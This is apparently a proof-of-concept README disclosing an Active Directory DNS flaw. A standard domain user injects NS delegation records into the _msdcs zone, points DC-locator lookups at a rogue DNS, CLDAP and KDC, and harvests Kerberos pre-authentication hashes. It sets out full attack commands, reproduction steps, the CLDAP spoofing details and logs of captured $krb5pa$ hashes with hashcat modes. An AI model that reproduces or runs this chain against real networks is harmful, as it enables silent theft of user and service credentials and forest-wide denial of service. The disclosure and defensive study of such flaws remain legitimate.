# ADIDNS-NS-Delegation-Injection
ADIDNS NS Delegation Injection Enables DC Locator Hijack and Kerberos Credential Theft

# ADIDNS NS Delegation Injection Enables DC Locator Hijack and Kerberos Credential Theft

## Using msdcs_hijack_poc.py

```
sudo python3 msdcs_hijack_poc.py \
      --domain cve.local --attacker-ip 192.168.15.238 \
      --real-dc 192.168.15.252 --member-ip 192.168.15.253 \
      --user 'cve.local/bob.marley:P@ssw0rd!' \
      --inject --iptables --proxy --out loot.krb5pa
```

### Expected Output

```
23:46:18.668  ================================================================
23:46:18.669  ADIDNS NS Delegation — DC Locator Hijack PoC
23:46:18.669  ================================================================
23:46:18.669    domain:      cve.local (CVE)
23:46:18.669    forest:      cve.local
23:46:18.669    dc-name:     rogue.cve.local (ROGUE)
23:46:18.669    attacker:    192.168.15.238
23:46:18.669    real DC:     192.168.15.252
23:46:18.669    site:        Default-First-Site-Name
23:46:18.669    KDC mode:    PROXY -> 192.168.15.252
23:46:18.669    output:      loot.krb5pa
23:46:18.669    inject:      True
23:46:18.669    iptables:    True (192.168.15.253)
23:46:18.669  
23:46:18.669    Chain: rogue NS (:53) -> rogue CLDAP (:389) -> rogue KDC (:88)
23:46:18.669  ================================================================
23:46:18.669  
23:46:18.669  [*] Step 1: Injecting ADIDNS records...
23:46:18.944  [+] LDAP bound as cve.local\bob.marley
23:46:18.958  [+] A ns1._msdcs.cve.local -> 192.168.15.238 (appended)
23:46:18.960  [+] NS dc._msdcs.cve.local -> ns1._msdcs.cve.local (appended)
23:46:18.962  [+] A rogue.cve.local -> 192.168.15.238 (appended)
23:46:18.962  
23:46:18.963  [*] Step 2: Setting up iptables forwarding...
23:46:18.968  [+] iptables: forwarding 192.168.15.253 -> 192.168.15.252 (except KDC/CLDAP)
23:46:18.968  
23:46:18.968  [*] Fetching domain GUID from real DC...
23:46:18.990  [+] Domain GUID: {4675c50b-0299-41c9-a117-40d5f3156af2}
23:46:18.991  [NS]  listening on 0.0.0.0:53/udp
23:46:18.991  [CLDAP] listening on 0.0.0.0:389/udp  dc=rogue.cve.local  flags=0x0003F3FD
23:46:18.991  
23:46:18.991  [*] All services running. Waiting for targets...
23:46:18.991      Trigger: reboot member, or run on member:
23:46:18.991  [KDC]  listening on 0.0.0.0:88 (udp+tcp), mode PROXY -> 192.168.15.252
23:46:18.991        ipconfig /flushdns && nltest /dsgetdc:cve.local /force
23:46:18.992      Press Ctrl+C to stop.
23:46:18.992  
```

## Windows Login

When a user logs in, or if you want to test then do a runas for another user from a client joined machine, we will retrieve the hash.

With the iptables and proxy, the user will still be able to login normally also.

### Expected Results

```
23:47:36.444  [CLDAP] 192.168.15.253   ping: DnsDomain=cve.local Host=WIN-EATQUVJV5HU NtVer=0x20000016
23:47:36.551  [KDC]  192.168.15.253  proxying no-preauth AS-REQ administrator@cve.local
23:47:36.557  [KDC]  192.168.15.253  *** HARVESTED administrator@cve.local (etype 18, hashcat -m 19900) ***
23:47:36.557         $krb5pa$18$administrator$cve.local$2ac461b2ac5c713cdce218d8fa4a5982887d13ad57b953e8acd4c89033bb04bc9bf0f15f8fe83b30644d063c32d68cfe2d644a16e2608481
23:47:36.557  [KDC]  192.168.15.253  proxying preauth'd AS-REQ administrator@cve.local
23:47:36.569  [CLDAP] 192.168.15.253   ping: DnsDomain=cve.local. Host=WIN-EATQUVJV5HU NtVer=0x20000016
```

## Cleanup

```
sudo python3 msdcs_hijack_poc.py \
      --domain cve.local --attacker-ip 192.168.15.238 \
      --real-dc 192.168.15.252 --member-ip 192.168.15.253 \
      --user 'cve.local/bob.marley:P@ssw0rd!' \
      --cleanup
```

## Summary

A vulnerability in default Active Directory-Integrated DNS (ADIDNS) zone permissions allows any authenticated domain user to inject NS delegation records into the `_msdcs.<forest>` forest DNS zone. This creates a zone cut that causes Domain Controller DNS servers to delegate DC locator SRV queries to an attacker-controlled nameserver, enabling transparent interception and harvesting of Kerberos AS-REQ pre-authentication credentials from domain members.

The attack requires only standard domain user credentials (no special privileges) and exploits default ADIDNS permissions present in all Active Directory deployments.

## Affected Products

- Windows Server 2022 (confirmed)
- Windows Server 2025 (present in test environment; same default permissions)
- All prior versions of Windows Server with Active Directory Domain Services
- All Active Directory forests with default ADIDNS zone permissions

## Vulnerability Details

### Root Cause

The `_msdcs.<forest>` DNS zone is stored as an Active Directory-Integrated DNS zone in the `ForestDnsZones` partition. Default ACLs on this zone grant **Authenticated Users** the ability to create new `dnsNode` objects. This permission is intentionally broad to support dynamic DNS registration by domain-joined machines.

However, this permission does not restrict the **type** of DNS records that can be created. An authenticated user can create:

- **NS records** — which create zone cuts (delegation points)
- **A records** — which serve as glue for NS delegations

When an NS record is created at a node like `dc._msdcs.<forest>`, it creates a zone cut. The DC's DNS server treats everything under `dc._msdcs.<forest>` as delegated to the nameserver specified in the NS record. This includes the critical DC locator SRV records:

- `_ldap._tcp.dc._msdcs.<forest>`
- `_ldap._tcp.<site>._sites.dc._msdcs.<forest>`
- `_kerberos._tcp.dc._msdcs.<forest>`

These records are used by the Windows DC locator algorithm (MS-ADTS Section 6.3.6) to discover Domain Controllers for authentication.

### Attack Flow

**Prerequisites (one-time, as any domain user):**

1. Create glue A record in `_msdcs.<forest>` zone:
   - Record: `ns1._msdcs.<forest>` → A → `<attacker IP>`
   
2. Create NS delegation record in `_msdcs.<forest>` zone:
   - Record: `dc._msdcs.<forest>` → NS → `ns1._msdcs.<forest>`

3. Create A record in `<domain>` zone (for rogue hostname resolution):
   - Record: `rogue.<domain>` → A → `<attacker IP>`

**Active exploitation (attacker runs three services):**

4. **Rogue authoritative DNS** (UDP 53) — Answers delegated SRV queries from the DC's DNS server. Returns SRV records pointing to `rogue.<domain>` with glue A records for the attacker IP.

5. **Rogue CLDAP responder** (UDP 389) — Answers DC locator netlogon ping queries (LOGON_SAM_LOGON_RESPONSE_EX, opcode 23). The response must match the real DC's format exactly:
   - Microsoft-specific BER encoding (4-byte definite-length for constructed types)
   - DNS name compression with offset pointers
   - Correct DC capability flags (0x0003F3FD)
   - NtVersion 0x00000005 (VERSION_1 | VERSION_5EX)
   - Matching DomainGuid, DnsDomainName, DnsForestName
   - The DnsHostName must be a name that resolves to the attacker IP (not the real DC's hostname, as the Kerberos SSP resolves this independently)

6. **Rogue KDC** (TCP+UDP 88) — In proxy mode: intercepts AS-REQ, extracts PA-ENC-TIMESTAMP (the crackable credential material), then forwards the request to the real KDC. The client receives a valid AS-REP and authenticates successfully. The attack is completely transparent.

**Trigger conditions:**

7. Any domain member that reboots, or any user/service that performs fresh Kerberos authentication, will:
   - Query DC locator → DNS delegated to attacker → SRV points to rogue
   - Send CLDAP ping to attacker → DC locator accepts rogue as valid DC
   - Send Kerberos AS-REQ to rogue KDC → credential harvested → proxied to real KDC
   - Authentication succeeds normally — the user is unaware

### Key Technical Observations

- **DC hostname matters for Kerberos**: The Windows Kerberos SSP resolves the DC hostname from the DC locator result independently for KDC selection. Using the real DC's hostname (e.g., `WIN-DC01.domain.com`) causes the Kerberos SSP to resolve it to the real DC's IP, bypassing the rogue. The rogue must use a hostname that resolves to the attacker's IP.

- **DC locator validates the CLDAP response**: The DomainGuid must match the real domain's GUID. The DnsDomainName must match the queried domain. The Flags must include the expected DC capabilities. BER encoding must use Microsoft's non-standard 4-byte definite-length form for constructed ASN.1 types.

- **The zone cut overrides local records**: Even though the DC's DNS zone contains the real SRV records for `_ldap._tcp.dc._msdcs.<forest>`, the NS delegation at `dc._msdcs.<forest>` takes precedence. The DC's DNS server delegates the query to the attacker's nameserver instead of returning its own records.

- **No fallback to domain zone for DC locator**: When the `_msdcs` DNS queries return results (from the attacker's rogue NS), the DC locator does not fall back to domain zone queries (`_ldap._tcp.<domain>`). If the attacker's CLDAP is offline, members get `ERROR_NO_SUCH_DOMAIN` (Denial of Service).

## Impact

### Confidentiality — HIGH
- **Machine account credential theft**: On reboot, domain members send AS-REQ with the machine account's PA-ENC-TIMESTAMP to the rogue KDC. While machine passwords are randomly generated (not crackable), this demonstrates the credential interception capability.
- **User credential theft (confirmed)**: Interactive logons (console, RDP, `runas`) send AS-REQ with user password-derived PA-ENC-TIMESTAMP. These are crackable offline with hashcat (mode 7500 for RC4/etype 23, mode 19900 for AES256/etype 18). Confirmed in testing with domain user bob.marley — credential harvested transparently during `runas` interactive logon.
- **Service account credential theft**: Services authenticating to the DC send their credentials through the rogue KDC.
- **Transparent operation**: In proxy mode, all authentications succeed normally. The attack leaves no client-side indicators.

### Availability — HIGH
- **DC locator Denial of Service**: If the rogue CLDAP is not running (or returns invalid responses), domain members cannot locate any DC. The DC locator returns `ERROR_NO_SUCH_DOMAIN`, preventing logons, Group Policy processing, and all domain-dependent operations.
- **Affects all members in the forest**: The `_msdcs` zone is forest-wide. The NS delegation affects DC locator queries from all domain members, not just those in a single domain.

### Integrity — LOW
- **DC impersonation**: The attacker's rogue is accepted as a valid DC by the DC locator. Applications trusting the DC locator result may connect to the attacker for LDAP, SMB, or other DC services.

## Proof of Concept

### Environment

| Role | Hostname | IP | OS |
|------|----------|----|----|
| DC1 | WIN-8OB8UA183GM | 192.168.15.252 | Server 2022 |
| DC2 | WIN-ABJPAOHJURR | 192.168.15.251 | Server 2025 |
| Member | WIN-EATQUVJV5HU | 192.168.15.253 | Server 2022 |
| Attacker | — | 192.168.15.238 | Kali Linux |
| Low-priv user | bob.marley | — | Domain Users only |

### Reproduction Steps

**Step 1: Inject ADIDNS records (as bob.marley, a standard domain user)**

```
# Glue A record for attacker's nameserver
python3 adidns_inject.py -u cve.local/bob.marley:password \
    --dc 192.168.15.252 --zone _msdcs.cve.local --domain cve.local \
    --forest --type A --record ns1 --data 192.168.15.238

# NS delegation at dc subtree
python3 adidns_inject.py -u cve.local/bob.marley:password \
    --dc 192.168.15.252 --zone _msdcs.cve.local --domain cve.local \
    --forest --type NS --record dc --data ns1._msdcs.cve.local

# A record for rogue hostname in domain zone
python3 adidns_inject.py -u cve.local/bob.marley:password \
    --dc 192.168.15.252 --zone cve.local \
    --type A --record rogue --data 192.168.15.238
```

**Step 2: Run the rogue services (on the attacker)**

```
# Single unified PoC (combines all three services)
sudo python3 msdcs_hijack_poc.py --domain cve.local \
    --attacker-ip 192.168.15.238 --real-dc 192.168.15.252 \
    --user 'cve.local/bob.marley:password' --proxy
```

**Step 3: Trigger on the member**

```
# Reboot the member, or:
ipconfig /flushdns
nltest /dsgetdc:cve.local /force
```

**Step 4: Observe machine account harvest (automatic on reboot)**

```
# DC locator returns attacker's IP:
DC: \\rogue.cve.local
Address: \\192.168.15.238
Dom Guid: 4675c50b-0299-41c9-a117-40d5f3156af2

# Rogue KDC harvests machine account AS-REQ (etype 23, RC4):
20:37:55  192.168.15.253  *** HARVESTED preauth for win-eatquvjv5hu$@CVE.LOCAL (etype 23, hashcat -m 7500) ***
    $krb5pa$23$win-eatquvjv5hu$$CVE.LOCAL$ded1f59cb17456b14aad9113...

# Rogue KDC harvests machine account AS-REQ in proxy mode (etype 18, AES256):
21:07:21  192.168.15.253  *** HARVESTED win-eatquvjv5hu$@CVE.LOCAL (etype 18, hashcat -m 19900) ***
    $krb5pa$18$win-eatquvjv5hu$$CVE.LOCAL$a66252fdba610d838d11a724...
```

**Step 5: Harvest user credentials (interactive logon)**

With the rogue KDC in proxy mode (transparent operation), any interactive logon (RDP, console, `runas`) on the member triggers user credential harvest:

```
# User runs: runas /user:cve.local\bob.marley cmd
# Rogue KDC output:
[KDC]  192.168.15.253  *** HARVESTED bob.marley@CVE.LOCAL (etype 18, hashcat -m 19900) ***
    $krb5pa$18$bob.marley$CVE.LOCAL$<cipher>...
[KDC]  192.168.15.253  proxying preauth'd AS-REQ bob.marley@CVE.LOCAL
# User's authentication succeeds normally — completely transparent
```

### Evidence

- DC locator on the member accepted the rogue CLDAP response and returned `DC: \\rogue.cve.local, Address: \\192.168.15.238`
- **Machine account harvest**: Rogue KDC received AS-REQ from the member's machine account (WIN-EATQUVJV5HU$) with PA-ENC-TIMESTAMP — four RC4 (etype 23) captures during a single reboot in harvest-only mode, plus AES256 (etype 18) captures in proxy mode
- **User account harvest**: Rogue KDC received AS-REQ from domain user bob.marley with PA-ENC-TIMESTAMP (etype 18, AES256) during interactive logon (`runas`). User's authentication succeeded transparently in proxy mode — the user was unaware of the interception
- In proxy mode, the rogue KDC forwards AS-REQ to the real KDC after harvesting, so all domain authentication succeeds normally. The attack is completely transparent to the end user
- All three ADIDNS record injections were performed as a standard domain user (bob.marley, member of Domain Users only)
